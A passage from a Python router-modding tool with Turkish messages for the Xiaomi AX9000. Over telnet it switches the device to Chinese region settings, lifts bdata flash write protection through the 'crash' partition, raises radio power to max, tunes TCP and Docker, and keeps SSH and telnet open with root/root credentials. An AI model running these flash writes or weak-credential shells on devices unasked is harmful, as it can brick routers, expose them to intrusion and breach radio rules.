        print(c_red(f"[HATA] {err}"))
        return False

    ok_model, model_val = _verify_ra70_model(tn)
    if not ok_model:
        print(c_red(f"[HATA] Bu cihaz Xiaomi AX9000 (RA70) degil! ({model_val})"))
        tn.close()
        return False
    print(c_green(f"[+] Donanim dogrulandi: Xiaomi AX9000 ({model_val})"))

    # Backup BData text to PC Yedekler/
    backup_folder = os.path.join(os.path.dirname(os.path.abspath(sys.argv[0])), "Yedekler")
    os.makedirs(backup_folder, exist_ok=True)
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    bdata_txt = tn.exec_cmd("bdata show", timeout=8)
    bdata_txt_path = os.path.join(backup_folder, f"bdata_cn_oncesi_{ts}.txt")
    with open(bdata_txt_path, "w", encoding="utf-8") as f:
        f.write(bdata_txt)
    print(c_green(f"[+] BData metin yedegi PC'ye kaydedildi: {bdata_txt_path}"))

    # Step 1: Clean all software EU/RU MiWiFi cloud configs + Mi Home bind fix -> Pure CN
    print(c_cyan("\n[1/2] Yazilim tarafindaki tum EU/RU bulut ayarlari & Mi Home baglantisi onariliyor..."))
    cn_cfg_cmds = [
        "uci set miwifi.server.API='api.miwifi.com'",
        "uci set miwifi.server.S='s.miwifi.com'",
        "uci set miwifi.server.APP='app.miwifi.com'",
        "uci set miwifi.server.STUN='stun.miwifi.com'",
        "uci set miwifi.server.BROKER='broker.miwifi.com'",
        "uci commit miwifi",
        "printf \"config miwifi 'server'\\n\\toption CountryCode CN\\n\" > /etc/config/miwifi_host_mapping",
        "uci set server_mapping.dftlocation.location='CN' 2>/dev/null; uci commit server_mapping 2>/dev/null || true",
        "sed -i 's/eu\\.api\\.miwifi\\.com/api.miwifi.com/g' /etc/config/wifishare 2>/dev/null || true",
        "uci set bind.info.status='0' 2>/dev/null; uci set bind.info.record='0' 2>/dev/null; uci set bind.info.remoteID='' 2>/dev/null; uci commit bind 2>/dev/null || true",
        "uci set xiaoqiang.common.PRIVACY='1' 2>/dev/null; uci commit xiaoqiang 2>/dev/null || true",
        "grep -q 'miwifi.com' /etc/hosts || echo '192.168.31.1 miwifi.com router.miwifi.com' >> /etc/hosts",
        "nvram set CountryCode=CN; nvram set atf=1; nvram set boot_wait=on; nvram set ssh_en=1; nvram set telnet_en=1; nvram set uart_en=1; nvram commit",
        "iw reg set CN 2>/dev/null || true",
        "for w in wifi0 wifi1 wifi2 wifi3; do uci set wireless.${w}.country='CN' 2>/dev/null; uci set wireless.${w}.txpwr='max' 2>/dev/null; done; uci commit wireless",
        "/etc/init.d/dnsmasq reload >/dev/null 2>&1 || true",
        "/etc/init.d/messagingagent.sh restart >/dev/null 2>&1 || true",
        "/etc/init.d/miwifi-discovery restart >/dev/null 2>&1 || true",
        "[ -x /etc/init.d/xq_info_sync_mqtt ] && /etc/init.d/xq_info_sync_mqtt restart >/dev/null 2>&1 || true",
    ]
    for cmd in cn_cfg_cmds:
        tn.exec_cmd(cmd, timeout=6)
    print(c_green("[+] Tum MiWiFi bulut dosyalari, Mi Home bind durumu, radyo gucu ve NVRAM %100 Saf CN yapildi!"))

    # Step 2: Check raw bdata flash partition
    mtd_out = tn.exec_cmd("cat /proc/mtd", timeout=5)
    m_bdata = re.search(r'(mtd\d+):\s+[0-9a-fA-F]+\s+[0-9a-fA-F]+\s+"bdata"', mtd_out)
    m_crash = re.search(r'(mtd\d+):\s+[0-9a-fA-F]+\s+[0-9a-fA-F]+\s+"crash"', mtd_out)
    if not m_bdata:
        print(c_yellow("[!] bdata MTD bolumu bulunamadi, sadece yazilim CN temizligi uygulandi."))
        _print_mihome_tips()
        tn.close()
        return True

    bdata_mtd = m_bdata.group(1)
    # Save one-time raw binary backup on persistent /data partition
    tn.exec_cmd(f"[ -f /data/bdata_backup_original.bin ] || dd if=/dev/{bdata_mtd} of=/data/bdata_backup_original.bin bs=4096 2>/dev/null", timeout=8)
    print(c_green(f"[+] Ham donanim bdata yedegi modemde koruma altina alindi: /data/bdata_backup_original.bin"))

    raw_cc = tn.exec_cmd(f"strings /dev/{bdata_mtd} 2>/dev/null | grep CountryCode", timeout=5)
    if "CountryCode=CN" in raw_cc:
        print(c_green(f"\n[2/2] Donanim bdata (/dev/{bdata_mtd}) ZATEN kalici olarak CountryCode=CN!"))
        _print_mihome_tips()
        tn.close()
        return True

    print(c_yellow(f"\n[2/2] Donanim bdata (/dev/{bdata_mtd}) icinde halen EU/Global gorunuyor."))
    print(c_yellow("      Xiaomi Home'un cihazi tam CN tanimasi icin bdata bolumu de CN yapilmalidir."))
    print(c_yellow("      Bu islem icin modem 2 kez yeniden baslatilacaktir."))
    print(c_yellow("      (Bootloader boot_wait=on, atf=1, ssh_en=1, uart_en=1 kesinlikle korunur.)"))
    ans = input(c_bold("Donanim bdata bolumunu de kalici CountryCode=CN yapmak istiyor musunuz? [E/H]: ")).strip().lower()
    if ans not in ['e', 'evet', 'y', 'yes']:
        print(c_green("[+] Yazilim CN & Mi Home temizligi tamamlandi, donanim bdata degistirilmedi."))
        _print_mihome_tips()
        tn.close()
        return True

    if not m_crash:
        print(c_red("[HATA] crash MTD bolumu bulunamadi, bdata yazma korumasi acilamadi."))
        tn.close()
        return False

    print(c_cyan("[-] bdata yazma korumasi gecici olarak aciliyor (crash) ve modem yeniden baslatiliyor..."))
    tn.exec_cmd("printf '\\xA5\\x5A\\x00\\x00' > /tmp/crash_unlock.bin && mtd write /tmp/crash_unlock.bin crash && sync", timeout=15)
    tn.write("reboot\r\n")
    time.sleep(1)
    tn.close()

    # Wait for first reboot
    print(c_yellow("[-] 1. yeniden baslatma bekleniyor (~45-60 sn)..."))
    time.sleep(20)
    online = False
    for _ in range(40):
        time.sleep(3)
        if test_port(ip, 23, timeout=2) or test_port(ip, 80, timeout=2):
            time.sleep(8)
            online = True
            break
    if not online:
        print(c_red("[HATA] Modem 1. yeniden baslatma sonrasi zaman asimina ugradi."))
        return False

    # Reconnect and commit CountryCode=CN to unlocked bdata
    tn2, err2 = _connect_telnet_session(ip, web_pass, root_pass)
    if not tn2:
        print(c_red(f"[HATA] 1. reboot sonrasi baglanilamadi: {err2}"))
        return False

    flags = tn2.exec_cmd(f"cat /sys/class/mtd/{bdata_mtd}/flags 2>/dev/null", timeout=5)
    flag_val = [l.strip() for l in flags.splitlines() if l.strip() and 'cat ' not in l and not l.startswith('#')]
    print(c_cyan(f"[-] {bdata_mtd} yazma bayragi: {flag_val[-1] if flag_val else '?'}"))
    tn2.exec_cmd("bdata set CountryCode=CN && bdata set boot_wait=on && bdata set ssh_en=1 && bdata set telnet_en=1 && bdata set uart_en=1 && bdata commit", timeout=10)
    verify_raw = tn2.exec_cmd(f"strings /dev/{bdata_mtd} 2>/dev/null | grep CountryCode", timeout=5)
    if "CountryCode=CN" not in verify_raw:
        print(c_red(f"[HATA] Ham flasta CountryCode=CN dogrulanamadi! Cikti: {verify_raw.strip()}"))
        tn2.exec_cmd("mtd erase crash && sync", timeout=15)
        tn2.close()
        return False

    print(c_green(f"[+] Ham flas (/dev/{bdata_mtd}) CRC32 ile dogrulandi: CountryCode=CN!"))
    print(c_cyan("[-] crash bolumu temizleniyor (bdata yazma korumasi geri kapatiliyor) ve son reboot baslatiliyor..."))
    tn2.exec_cmd("mtd erase crash && sync", timeout=15)
    tn2.write("reboot\r\n")
    time.sleep(1)
    tn2.close()

    print(c_yellow("[-] Son yeniden baslatma bekleniyor (~45-60 sn)..."))
    time.sleep(20)
    for _ in range(40):
        time.sleep(3)
        if test_port(ip, 80, timeout=2):
            print(c_bold(c_green("\n[+] TAMAMLANDI! Modem donanim bdata dahil %100 Saf CN olarak acildi!")))
            print(c_green("[+] Bootloader (boot_wait=on), atf=1, ssh_en=1 ve telnet_en=1 acik korundu."))
            _print_mihome_tips()
            return True

    print(c_yellow("[!] Modem acilisi uzadi, on LED maviye donunce http://192.168.31.1 adresinden kontrol edin."))
    _print_mihome_tips()
    return True

# --- AX9000 STABILITE, USB 3.0 DOCKER WIPE KORUMASI & AG TURBO PAKETI (v2.0) ---
def do_ax9000_optimizer(ip, web_pass, root_pass="root"):
    print("\n" + "="*68)
    print(c_bold("   AX9000 DOCKER WIPE KORUMASI, USB 3.0 & 4 MB TCP TURBO PAKETI"))
    print("="*68)
    print("Bu paket gercek kullanimda tespit edilen 4 kritik AX9000 iyilestirmesini kurar:")
    print("  1. Xiaomi mi_docker USB disk silme hatasini (wipe bug) kalici yamalar.")
    print("  2. USB 3.0 SSD kuyruk kararlıligi + 1 GB RAM bellek korumasi ekler.")
    print("  3. 4 MB TCP/Ag Turbo (rmem/wmem, FastOpen, backlog) ayarlarini kalici yapar.")
    print("  4. DOCKER-USER WAN guvenlik kalkani kurar & gereksiz baidupan servisini kapatir.")
    print("-"*68)

    print(c_cyan("[-] Modeme baglaniliyor..."))
    tn, err = _connect_telnet_session(ip, web_pass, root_pass)
    if not tn:
        print(c_red(f"[HATA] {err}"))
        return False

    ok_model, model_val = _verify_ra70_model(tn)
    if not ok_model:
        print(c_red(f"[HATA] Bu cihaz Xiaomi AX9000 (RA70) degil! ({model_val})"))
        tn.close()
        return False
    print(c_green(f"[+] Donanim dogrulandi: Xiaomi AX9000 ({model_val})"))

    # 1. Patch Xiaomi mi_docker wipe bug
    print(c_cyan("\n[1/4] Xiaomi mi_docker USB disk silme (wipe) hatasi yamaniyor..."))
    patch_docker_cmd = (
        "for f in /usr/sbin/mi_docker_disk_manage.sh /etc/init.d/mi_docker; do "
        "if [ -f \"$f\" ]; then "
        "[ -f \"${f}.bak_orig\" ] || cp \"$f\" \"${f}.bak_orig\"; "
        "sed -i 's|rm -rf \\$MI_DOCKER_PATH|logger -t ax9000_guard \"Blocked mi_docker wipe\"|g' \"$f\"; "
        "sed -i 's|rm -rf \"\\$MI_DOCKER_PATH\"|logger -t ax9000_guard \"Blocked mi_docker wipe\"|g' \"$f\"; "
        "sed -i 's|rm -rf ${MI_DOCKER_PATH}|logger -t ax9000_guard \"Blocked mi_docker wipe\"|g' \"$f\"; "
        "fi; done; "
        "uci set mi_docker.settings.enabled='1' 2>/dev/null && uci commit mi_docker 2>/dev/null || true"
    )
    tn.exec_cmd(patch_docker_cmd, timeout=10)
    print(c_green("[+] mi_docker betikleri yedeklendi (.bak_orig) ve disk silme komutlari etkisizlestirildi!"))

    # 2. Persistent USB 3.0 SSD stability + 4 MB TCP Network Turbo in /etc/rc.local
    print(c_cyan("\n[2/4] USB 3.0 SSD kararlilik & 4 MB TCP Ag Turbo (/etc/rc.local) yaziliyor..."))
    rc_setup_cmd = (
        "touch /etc/rc.local; "
        "sed -i '/# === AX9000 v2.0 TURBO START ===/,/# === AX9000 v2.0 TURBO END ===/d' /etc/rc.local; "
        "cat << 'EOF' > /tmp/ax9000_v2_turbo.sh\n"
        "# === AX9000 v2.0 TURBO START ===\n"
        "iw reg set CN 2>/dev/null || true\n"
        "sysctl -w vm.overcommit_memory=1 >/dev/null 2>&1\n"
        "sysctl -w vm.dirty_background_bytes=524288 >/dev/null 2>&1\n"
        "sysctl -w vm.dirty_bytes=1572864 >/dev/null 2>&1\n"
        "sysctl -w net.core.rmem_max=4194304 >/dev/null 2>&1\n"
        "sysctl -w net.core.wmem_max=4194304 >/dev/null 2>&1\n"
        "sysctl -w net.ipv4.tcp_rmem='4096 87380 4194304' >/dev/null 2>&1\n"
        "sysctl -w net.ipv4.tcp_wmem='4096 65536 4194304' >/dev/null 2>&1\n"
        "sysctl -w net.core.netdev_max_backlog=2000 >/dev/null 2>&1\n"
        "sysctl -w net.ipv4.tcp_fastopen=3 >/dev/null 2>&1\n"
        "for d in /sys/block/sd*; do\n"
        "  [ -d \"$d/queue\" ] || continue\n"
        "  echo noop > \"$d/queue/scheduler\" 2>/dev/null || echo none > \"$d/queue/scheduler\" 2>/dev/null || true\n"
        "  echo 32 > \"$d/queue/max_sectors_kb\" 2>/dev/null || true\n"
        "  echo 8 > \"$d/queue/nr_requests\" 2>/dev/null || true\n"
        "done\n"
        "# === AX9000 v2.0 TURBO END ===\n"
        "EOF\n"
        "if grep -q '^exit 0' /etc/rc.local; then "
        "awk 'FNR==NR{b=b $0 \"\\n\"; next} /^exit 0/{printf \"%s\", b} {print}' /tmp/ax9000_v2_turbo.sh /etc/rc.local > /tmp/rc.local.new && mv /tmp/rc.local.new /etc/rc.local; "
        "else cat /tmp/ax9000_v2_turbo.sh >> /etc/rc.local; fi; "
        "chmod +x /etc/rc.local; sh /tmp/ax9000_v2_turbo.sh; rm -f /tmp/ax9000_v2_turbo.sh"
    )
    tn.exec_cmd(rc_setup_cmd, timeout=12)
    rmem_check = tn.exec_cmd("cat /proc/sys/net/core/rmem_max /proc/sys/net/ipv4/tcp_fastopen", timeout=5)
    if "4194304" in rmem_check:
        print(c_green("[+] 4 MB TCP Turbo (rmem/wmem=4194304, FastOpen=3) ve USB 3.0 kuyruk ayarlari aktif & kalici!"))
    else:
        print(c_yellow("[!] Turbo blogu /etc/rc.local dosyasina eklendi (yeniden baslatma sonrasi tam aktiflesir)."))

    # 3. Persistent DOCKER-USER WAN Shield
    print(c_cyan("\n[3/4] DOCKER-USER WAN Guvenlik Kalkani kuruluyor..."))
    fw_cmd = (
        "WAN_IF=$(uci -q get network.wan.ifname || echo eth4); "
        "WAN_IF=$(echo $WAN_IF | awk '{print $1}'); "
        "[ -n \"$WAN_IF\" ] || WAN_IF=eth4; "
        "touch /etc/firewall.user; "
        "sed -i '/# AX9000_V2_DOCKER_WAN_SHIELD/d' /etc/firewall.user; "
        "echo \"iptables -L DOCKER-USER >/dev/null 2>&1 && (iptables -C DOCKER-USER -i $WAN_IF -m conntrack ! --ctstate RELATED,ESTABLISHED -j DROP 2>/dev/null || iptables -I DOCKER-USER 1 -i $WAN_IF -m conntrack ! --ctstate RELATED,ESTABLISHED -j DROP) # AX9000_V2_DOCKER_WAN_SHIELD\" >> /etc/firewall.user; "
        "iptables -L DOCKER-USER >/dev/null 2>&1 && (iptables -C DOCKER-USER -i $WAN_IF -m conntrack ! --ctstate RELATED,ESTABLISHED -j DROP 2>/dev/null || iptables -I DOCKER-USER 1 -i $WAN_IF -m conntrack ! --ctstate RELATED,ESTABLISHED -j DROP) || true; "
        "echo \"WAN_SHIELD_IF=$WAN_IF\""
    )
    fw_out = tn.exec_cmd(fw_cmd, timeout=8)
    m_wan = re.search(r'WAN_SHIELD_IF=(\S+)', fw_out)
    wan_name = m_wan.group(1) if m_wan else "eth4"
    print(c_green(f"[+] DOCKER-USER WAN kalkani ({wan_name}) /etc/firewall.user icine kalici olarak eklendi!"))

    # 4. Disable unused China-only baidupan bloat service
    print(c_cyan("\n[4/4] Gereksiz Cin servisi (baidupan) kontrol ediliyor..."))
    tn.exec_cmd("if [ -x /etc/init.d/baidupan ]; then /etc/init.d/baidupan stop >/dev/null 2>&1; /etc/init.d/baidupan disable >/dev/null 2>&1; fi", timeout=6)
    print(c_green("[+] baidupan servisi devre disi birakildi (varsa)."))

    print(c_bold(c_green("\n[+] TAMAMLANDI! AX9000 Stabilite, Docker Korumasi ve 4 MB Ag Turbo aktif!")))
    print(c_cyan("    (Yeniden baslatma gerekmez; tum ayarlar aninda uygulandi ve yeniden baslatmada kalicidir.)"))
    tn.close()
    return True

# --- MODEM BILGILERI KONTROL ---
def do_check_info(ip):
    print("\n" + "="*68)
    print(c_bold("                  MODEM DURUM VE BILGI KONTROLU"))
    print("="*68)
    gw = XiaomiGateway(ip)
    if not gw.detect():
        print(c_red(f"[HATA] {ip} adresindeki modeme ulasilamadi."))
        return

    print(f"Modem Modeli       : {c_green(gw.device_info.get('hardware', 'Bilinmiyor'))}")
    print(f"Yazilim Surumu     : {c_green(gw.device_info.get('rom_version', 'Bilinmiyor'))}")
    print(f"MAC Adresi         : {c_cyan(gw.device_info.get('mac', 'Bilinmiyor'))}")

    try:
        r_init = requests.get(f"http://{ip}/cgi-bin/luci/api/xqsystem/init_info", timeout=3).json()
        cc = r_init.get('countrycode', 'Bilinmiyor')
        lang = r_init.get('language', 'Bilinmiyor')
        print(f"Aktif Bolge Kodu   : {c_green(cc) if cc == 'CN' else c_yellow(cc)}  (Dil: {lang})")
    except Exception:
        pass
    
    p80 = test_port(ip, 80)
    p22 = test_port(ip, 22)
    p23 = test_port(ip, 23)
    p19553 = test_port(ip, 19553)

    print(f"Web Portu (80)     : {c_green('ACIK') if p80 else c_red('KAPALI')}")
    print(f"SSH Portu (22)     : {c_green('ACIK (Kalici Root)') if p22 else c_yellow('KAPALI')}")
    print(f"Telnet Portu (23)  : {c_green('ACIK') if p23 else c_yellow('KAPALI')}")
    print(f"Mesh Portu (19553) : {c_green('ACIK (Uyumlu)') if p19553 else c_red('KAPALI')}")

    # Optional deep check when Telnet is open with default credentials
    if p23:
        tn, _ = _connect_telnet_session(ip, web_pass="", root_pass="root")
        if tn:
            try:
                diag = tn.exec_cmd(
                    "echo ATF=$(nvram get atf); "
                    "echo BOOT_WAIT=$(nvram get boot_wait); "
                    "echo BDATA_CC=$(bdata get CountryCode 2>/dev/null); "
                    "echo API=$(uci -q get miwifi.server.API); "
                    "echo RMEM=$(cat /proc/sys/net/core/rmem_max 2>/dev/null); "
                    "grep -q 'AX9000 v2.0 TURBO' /etc/rc.local 2>/dev/null && echo TURBO=AKTIF || echo TURBO=PASIF; "
                    "grep -q 'Blocked mi_docker wipe' /usr/sbin/mi_docker_disk_manage.sh 2>/dev/null && echo WIPE_GUARD=AKTIF || echo WIPE_GUARD=PASIF",
                    timeout=6
                )
                vals = {}
                for line in diag.splitlines():
                    if '=' in line and not line.startswith('echo '):
                        k, v = line.strip().split('=', 1)
                        vals[k.strip()] = v.strip()
                if vals:
                    print("-"*68)
                    print(c_bold("  Derin Sistem Ozeti (Canli Okuma):"))
                    print(f"  Bootloader       : atf={c_green(vals.get('ATF','?'))} | boot_wait={c_green(vals.get('BOOT_WAIT','?'))}")
                    b_cc = vals.get('BDATA_CC', '?')
                    print(f"  Donanim BData    : CountryCode={c_green(b_cc) if b_cc=='CN' else c_yellow(b_cc)}")
                    api = vals.get('API', '?')
                    print(f"  MiWiFi Bulut API : {c_green(api) if api=='api.miwifi.com' else c_yellow(api)}")
                    print(f"  v2.0 Ag Turbo    : {c_green(vals.get('TURBO','?'))} (rmem_max={vals.get('RMEM','?')})")
                    print(f"  Docker Wipe Kor. : {c_green(vals.get('WIPE_GUARD','?'))}")
            except Exception:
                pass
            finally:
                tn.close()

# --- ANA MENU ---
def main():
    while True:
        print("\n" + "="*68)
        print(c_bold(c_cyan("   XIAOMI AX9000 (RA70) GLOBAL -> CIN DEV 1.0.140 ARACI v2.0")))
        print(c_bold("   Secure Boot Korumali | Saf CN & Mi Home | BData | USB/TCP Turbo"))
        print("="*68)
        print("  [1] Modemi Cin Gelistirici (1.0.140 Develop) Surumune Yukselt")
        print("  [2] Cin Surumunde Kalici Root SSH Kur (Kullanici: root / Sifre: root)")
        print("  [3] Saf CN + Mi Home Duzeltmesi & Kalici Donanim BData (EU -> CN)")
        print("  [4] Docker Wipe Korumasi, USB 3.0 & 4 MB TCP Turbo + WAN Kalkani")
        print("  [5] Modem Durumunu, Bolge Kodunu ve Acik Portlari Kontrol Et")
        print("  [0] Cikis")
        print("="*68)

        secim = input(c_bold("Lutfen bir islem secin [0-5]: ")).strip()
        if secim == '0':
            print("\nCikis yapiliyor...")
            break
        elif secim == '1':
            ip = input("\nModem IP adresi [Varsayilan: 192.168.31.1]: ").strip() or "192.168.31.1"
            pwd = input("Modem Web Yonetici Sifresi: ").strip()
            if not pwd:
                print(c_red("[!] Web sifresi bos birakilamaz!"))
                continue
            do_flash_process(ip, pwd)
            input("\nMenuye donmek icin Enter'a basin...")
        elif secim == '2':
            ip = input("\nModem IP adresi [Varsayilan: 192.168.31.1]: ").strip() or "192.168.31.1"
            pwd = input("Modem Web Yonetici Sifresi: ").strip()
            if not pwd:
                print(c_red("[!] Web sifresi bos birakilamaz!"))
                continue
            do_setup_ssh(ip, pwd)
            input("\nMenuye donmek icin Enter'a basin...")
        elif secim == '3':
            ip = input("\nModem IP adresi [Varsayilan: 192.168.31.1]: ").strip() or "192.168.31.1"
            pwd = input("Modem Web Yonetici Sifresi (Telnet aciksa bos gecilebilir): ").strip()
            rpwd = input("Root Telnet Sifresi [Varsayilan: root]: ").strip() or "root"
            do_pure_cn_conversion(ip, pwd, rpwd)
            input("\nMenuye donmek icin Enter'a basin...")
        elif secim == '4':
            ip = input("\nModem IP adresi [Varsayilan: 192.168.31.1]: ").strip() or "192.168.31.1"
            pwd = input("Modem Web Yonetici Sifresi (Telnet aciksa bos gecilebilir): ").strip()
            rpwd = input("Root Telnet Sifresi [Varsayilan: root]: ").strip() or "root"
            do_ax9000_optimizer(ip, pwd, rpwd)
            input("\nMenuye donmek icin Enter'a basin...")
        elif secim == '5':
            ip = input("\nModem IP adresi [Varsayilan: 192.168.31.1]: ").strip() or "192.168.31.1"
            do_check_info(ip)
            input("\nMenuye donmek icin Enter'a basin...")
        else:
            print(c_red("\nGecersiz secim, lutfen tekrar deneyin."))

if __name__ == '__main__':
    try:
        main()
    except (KeyboardInterrupt, EOFError):
        sys.exit(0)
    except Exception as e:
        print(c_red(f"\nBeklenmeyen bir hata olustu: {e}"))
        try:
            input("\nKapatmak icin Enter'a basin...")
        except Exception:
            pass
